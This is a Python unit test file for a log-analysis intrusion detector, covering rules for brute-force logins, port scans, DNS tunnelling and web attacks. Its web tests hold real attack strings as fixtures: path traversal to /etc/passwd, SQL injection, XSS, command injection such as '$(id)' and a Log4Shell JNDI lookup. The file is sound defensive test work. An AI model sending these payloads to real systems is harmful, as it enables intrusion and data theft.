import unittest
from unittest import mock

from logsentry import rules
from logsentry.config import Config
from logsentry.rules import RULES
from tests.helpers import ev


def only(alerts, rule):
    return [a for a in alerts if a["rule"] == rule]


class AuthenticationRuleTests(unittest.TestCase):
    def test_failed_login_triggers_at_or_above_threshold(self):
        events = [ev(i, "203.0.113.45", "failed_login", "Failed password") for i in range(6)]
        alerts = rules.detect_failed_logins(events, Config(threshold=5, window=5))
        self.assertEqual(len(alerts), 1)
        self.assertEqual(len(alerts[0]["event_indices"]), 5)
        self.assertEqual(alerts[0]["total_failed_attempts"], 6)

    def test_below_threshold_and_outside_window(self):
        few = [ev(i, "203.0.113.45", "failed_login") for i in range(4)]
        self.assertEqual(rules.detect_failed_logins(few, Config()), [])
        spread = [ev(i * 120, "203.0.113.45", "failed_login") for i in range(10)]   # 1 per 2 min
        self.assertEqual(rules.detect_failed_logins(spread, Config(threshold=5, window=5)), [])

    def test_failures_are_counted_per_source(self):
        events = [ev(i, f"203.0.113.{i}", "failed_login") for i in range(1, 8)]
        self.assertEqual(rules.detect_failed_logins(events, Config()), [])

    def test_events_without_ip_or_time_are_ignored(self):
        events = [ev(i, None, "failed_login") for i in range(6)]
        self.assertEqual(rules.detect_failed_logins(events, Config()), [])

    def test_password_spraying_needs_distinct_users(self):
        same = [ev(i, "203.0.113.9", "failed_login", user="root") for i in range(8)]
        self.assertEqual(rules.detect_password_spraying(same, Config()), [])
        many = [ev(i * 5, "203.0.113.9", "failed_login", user=f"u{i}") for i in range(6)]
        alerts = rules.detect_password_spraying(many, Config(spray_users=5))
        self.assertEqual(len(alerts), 1)
        self.assertEqual(len(alerts[0]["usernames"]), 5)   # alert fires at the 5th distinct user

    def test_invalid_user_lines_count_for_spraying_but_not_brute_force(self):
        events = [ev(i, "203.0.113.9", "invalid_user", f"Invalid user u{i} from 203.0.113.9") for i in range(6)]
        self.assertEqual(len(rules.detect_password_spraying(events, Config())), 1)
        self.assertEqual(rules.detect_failed_logins(events, Config()), [])

    def test_success_after_failures(self):
        events = [ev(i * 5, "203.0.113.77", "failed_login", user="root") for i in range(4)]
        events.append(ev(60, "203.0.113.77", "login_success", user="root"))
        alerts = rules.detect_compromise_sequence(events, Config(compromise_failures=3))
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["account"], "root")
        self.assertEqual(len(alerts[0]["event_indices"]), 5)

    def test_success_from_other_ip_or_too_late_is_ignored(self):
        events = [ev(i, "203.0.113.77", "failed_login") for i in range(4)]
        events.append(ev(30, "198.51.100.1", "login_success"))
        events.append(ev(4000, "203.0.113.77", "login_success"))
        self.assertEqual(rules.detect_compromise_sequence(events, Config()), [])

    def test_off_hours_login(self):
        late = ev(0, "198.51.100.5", "login_success", user="deploy")
        late["timestamp"] = "2026-11-10T03:15:00Z"
        noon = ev(0, "198.51.100.5", "login_success")
        noon["timestamp"] = "2026-11-10T12:00:00Z"
        alerts = rules.detect_off_hours_logins([late, noon], Config())
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["event_indices"], [0])
        self.assertEqual(rules.detect_off_hours_logins([late], Config(work_start=None, work_end=None)), [])

    def test_off_hours_wrapping_range(self):
        night_shift = Config(work_start=22, work_end=6)
        inside = ev(0, "198.51.100.5", "login_success")
        inside["timestamp"] = "2026-11-10T23:00:00Z"
        outside = ev(0, "198.51.100.5", "login_success")
        outside["timestamp"] = "2026-11-10T12:00:00Z"
        self.assertEqual(len(rules.detect_off_hours_logins([inside, outside], night_shift)), 1)

    def test_privilege_strong_indicators(self):
        events = [ev(0, None, "log_event", "sudo: bob : user NOT in sudoers ; COMMAND=/bin/bash"),
                  ev(1, None, "log_event", "usermod[1]: add 'bob' to group 'sudo'"),
                  ev(2, None, "group_membership_change", "x")]
        self.assertEqual(len(rules.detect_privilege_escalation(events, Config())), 3)

    def test_privilege_weak_needs_threshold(self):
        weak = lambda i: ev(i * 5, None, "log_event", "su[1]: FAILED SU (to root) carol on pts/1")  # noqa: E731
        self.assertEqual(rules.detect_privilege_escalation([weak(0), weak(1)], Config()), [])
        self.assertEqual(len(rules.detect_privilege_escalation([weak(i) for i in range(3)], Config())), 1)


class NetworkRuleTests(unittest.TestCase):
    def test_port_scan_uses_distinct_destination_ports(self):
        events = [ev(0, "203.0.113.9", "tcp_packet", "TCP packet", dst="192.0.2.8", dst_port=str(p))
                  for p in range(20, 30)]
        alerts = rules.detect_port_scans(events, Config(port_threshold=10))
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["destination_ports"], list(range(20, 30)))

    def test_same_port_repeated_is_not_a_scan(self):
        events = [ev(i, "203.0.113.9", "tcp_packet", dst_port="443") for i in range(50)]
        self.assertEqual(rules.detect_port_scans(events, Config()), [])

    def test_port_scan_ignores_non_packet_events(self):
        events = [ev(0, "203.0.113.9", "http_request", dst_port=str(p)) for p in range(20, 40)]
        self.assertEqual(rules.detect_port_scans(events, Config()), [])

    def test_port_scan_from_firewall_log(self):
        events = [ev(i, "203.0.113.9", "firewall_deny", dst_port=str(p)) for i, p in enumerate(range(1, 15))]
        self.assertEqual(len(rules.detect_port_scans(events, Config())), 1)

    def test_high_packet_rate(self):
        events = [ev(i * 0.1, "203.0.113.9", "tcp_packet") for i in range(120)]
        self.assertEqual(len(rules.detect_high_packet_rate(events, Config(rate_threshold=100))), 1)
        self.assertEqual(rules.detect_high_packet_rate(events[:50], Config(rate_threshold=100)), [])

    def test_traffic_spike(self):
        events = []
        for minute in range(30):                       # steady background: 2 events per minute
            events += [ev(minute * 60, "198.51.100.1", "log_event") for _ in range(2)]
        events += [ev(15 * 60 + 5, "203.0.113.50", "log_event") for _ in range(80)]
        alerts = rules.detect_traffic_spikes(events, Config(zscore_min_events=50))
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["src_ip"], "203.0.113.50")
        self.assertGreater(alerts[0]["z_score"], 3)

    def test_traffic_spike_needs_enough_history(self):
        events = [ev(i, "203.0.113.50", "log_event") for i in range(100)]
        self.assertEqual(rules.detect_traffic_spikes(events, Config()), [])

    def test_dns_name_heuristics(self):
        self.assertFalse(rules.suspicious_dns_name("www.example.com"))
        self.assertFalse(rules.suspicious_dns_name("ip-10-0-0-1.ec2.internal"))
        self.assertTrue(rules.suspicious_dns_name("a" * 50 + ".evil.example"))
        self.assertTrue(rules.suspicious_dns_name("q8z1x7c4v2b9n5m3k6j4h2g8f1d5.t.example"))

    def test_dns_tunnelling_alert(self):
        label = "q8z1x7c4v2b9n5m3k6j4h2g8f1d5s7"
        events = [ev(i * 10, "192.0.2.77", "dns_query", dns_query=f"{label}{i}.t.example") for i in range(6)]
        alerts = rules.detect_dns_tunnelling(events, Config(dns_threshold=5))
        self.assertEqual(len(alerts), 1)
        self.assertEqual(len(alerts[0]["examples"]), 3)


class WebRuleTests(unittest.TestCase):
    def http(self, uri, ip="198.51.100.31", **fields):
        return ev(0, ip, "http_request", f"GET {uri}", http_uri=uri, **fields)

    def test_encoded_traversal(self):
        self.assertEqual(len(rules.detect_suspicious_http([self.http("/%2e%2e%2fetc/passwd")])), 1)

    def test_double_encoded_traversal(self):
        self.assertEqual(len(rules.detect_suspicious_http([self.http("/%252e%252e%252fetc/passwd")])), 1)

    def test_traversal_in_query_string(self):
        self.assertEqual(len(rules.detect_suspicious_http([self.http("/download?file=..%2f..%2fetc%2fpasswd")])), 1)

    def test_sensitive_paths(self):
        for path in ("/.env", "/.env.bak", "/wp-login.php", "/.git/config", "/phpmyadmin/", "/admin",
                     "/admin/login", "/server-status?auto", "//wp-admin//x"):
            self.assertEqual(len(rules.detect_suspicious_http([self.http(path)])), 1, path)

    def test_admin_rule_does_not_match_unrelated_prefix(self):
        for path in ("/administrator-guide", "/adminstuff", "/about", "/products?id=1", "/envelope"):
            self.assertEqual(rules.detect_suspicious_http([self.http(path)]), [], path)

    def test_uri_taken_from_raw_when_no_field(self):
        event = ev(0, "198.51.100.2", "http_request", "GET /.env")
        event["fields"].pop("http_uri", None)
        self.assertEqual(len(rules.detect_suspicious_http([event])), 1)

    def attacks(self, uri, **kw):
        return {a["rule"] for a in rules.detect_web_attacks([self.http(uri, **kw)])}

    def test_sql_injection(self):
        for uri in ("/p?id=1%27%20OR%20%271%27%3D%271", "/p?id=1+UNION+SELECT+user,pass+FROM+t--",
                    "/p?id=1;DROP+TABLE+users", "/p?id=1+AND+SLEEP(5)", "/p?id=1%20or%201=1"):
            self.assertIn("sql_injection", self.attacks(uri), uri)

    def test_xss(self):
        for uri in ("/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "/s?q=javascript:alert(1)",
                    "/s?q=%22%20onerror=alert(1)"):
            self.assertIn("cross_site_scripting", self.attacks(uri), uri)

    def test_command_injection(self):
        for uri in ("/ping?host=127.0.0.1;cat%20/etc/passwd", "/p?x=%7C%20whoami", "/p?x=$(id)", "/p?c=/bin/sh"):
            self.assertIn("command_injection", self.attacks(uri), uri)

    def test_log4shell_in_uri_and_user_agent(self):
        self.assertIn("log4shell_exploit", self.attacks("/?x=${jndi:ldap://203.0.113.5/a}"))
        self.assertIn("log4shell_exploit", self.attacks("/", user_agent="${jndi:ldap://x/a}", log_format="apache_combined"))

    def test_benign_requests_are_quiet(self):
        for uri in ("/", "/products?id=12&sort=asc", "/search?q=red+shoes", "/about?lang=en&ref=home",
                    "/blog/select-the-best-or-the-worst", "/assets/site.css?v=3"):
            self.assertEqual(self.attacks(uri), set(), uri)
        self.assertEqual(self.attacks("/", user_agent="Mozilla/5.0 (X11; Linux x86_64) Firefox/126.0",
                                      log_format="apache_combined"), set())

    def test_non_http_events_are_ignored(self):
        event = ev(0, "1.1.1.1", "failed_login", "Failed password <script>")
        self.assertEqual(rules.detect_web_attacks([event]), [])

    def test_scanner_user_agents(self):
        for agent in ("sqlmap/1.7", "Mozilla/5.00 (Nikto/2.1.6)", "Nmap Scripting Engine", "gobuster/3.5"):
            event = ev(0, "198.51.100.9", "http_request", "GET /", user_agent=agent)
            self.assertEqual(len(rules.detect_scanner_agents([event])), 1, agent)
        quiet = ev(0, "198.51.100.9", "http_request", "GET /", user_agent="Mozilla/5.0 Firefox")
        self.assertEqual(rules.detect_scanner_agents([quiet]), [])

    def test_http_error_burst(self):
        events = [ev(i, "203.0.113.60", "http_request", f"GET /x{i}", http_status="404") for i in range(25)]
        alerts = rules.detect_http_error_bursts(events, Config(error_threshold=20))
        self.assertEqual(len(alerts), 1)
        ok = [ev(i, "203.0.113.60", "http_request", "GET /", http_status="200") for i in range(60)]
        self.assertEqual(rules.detect_http_error_bursts(ok, Config()), [])
        server_errors = [ev(i, "203.0.113.60", "http_request", "GET /", http_status="503") for i in range(60)]
        self.assertEqual(rules.detect_http_error_bursts(server_errors, Config()), [])


class IntelligenceAndEngineTests(unittest.TestCase):
    def test_blocklist_single_ip_and_cidr(self):
        events = [ev(0, "203.0.113.99", "log_event"), ev(1, "198.51.100.17", "log_event"),
                  ev(2, "192.0.2.1", "log_event", dst="203.0.113.99"), ev(3, "192.0.2.2", "log_event")]
        alerts = rules.detect_blocklisted(events, Config(blocklist=["203.0.113.99", "198.51.100.16/28"]))
        self.assertEqual(sorted(a["event_indices"][0] for a in alerts), [0, 1, 2])
        self.assertEqual(rules.detect_blocklisted(events, Config()), [])

    def test_blocklist_mixes_ipv4_and_ipv6_safely(self):
        events = [ev(0, "2001:db8::1", "log_event"), ev(1, "203.0.113.99", "log_event")]
        alerts = rules.detect_blocklisted(events, Config(blocklist=["2001:db8::/32", "203.0.113.99"]))
        self.assertEqual(len(alerts), 2)

    def test_sliding_window_bounds_are_inclusive(self):
        from datetime import timedelta
        from tests.helpers import T0
        records = [(T0 + timedelta(minutes=m), m) for m in (0, 5, 5, 11)]
        sizes = [len(recent) for _, recent in rules.sliding_window(records, timedelta(minutes=5))]
        self.assertEqual(sizes, [1, 2, 3, 1])    # exactly 5 min apart is inside; 6 min apart is not

    def test_disabled_rules_are_removed(self):
        events = [ev(i, "203.0.113.45", "failed_login") for i in range(6)]
        self.assertEqual(len(rules.run_detections(events, Config())), 1)
        self.assertEqual(rules.run_detections(events, Config(disabled_rules=["repeated_failed_logins"])), [])

    def test_crashing_detector_is_reported_not_fatal(self):
        events = [ev(i, "203.0.113.45", "failed_login") for i in range(6)]
        errors = []
        broken = [("boom", mock.Mock(side_effect=RuntimeError("nope")))] + rules.DETECTORS
        with mock.patch.object(rules, "DETECTORS", broken):
            alerts = rules.run_detections(events, Config(), errors)
        self.assertEqual(len(alerts), 1)
        self.assertEqual(errors, [{"detector": "boom", "error": "RuntimeError: nope"}])

    def test_every_alert_rule_is_registered(self):
        self.assertTrue(all(0 < info.base_score <= 100 and 0 < info.confidence <= 1 for info in RULES.values()))
        self.assertGreaterEqual(len(RULES), 18)


if __name__ == "__main__":
    unittest.main()
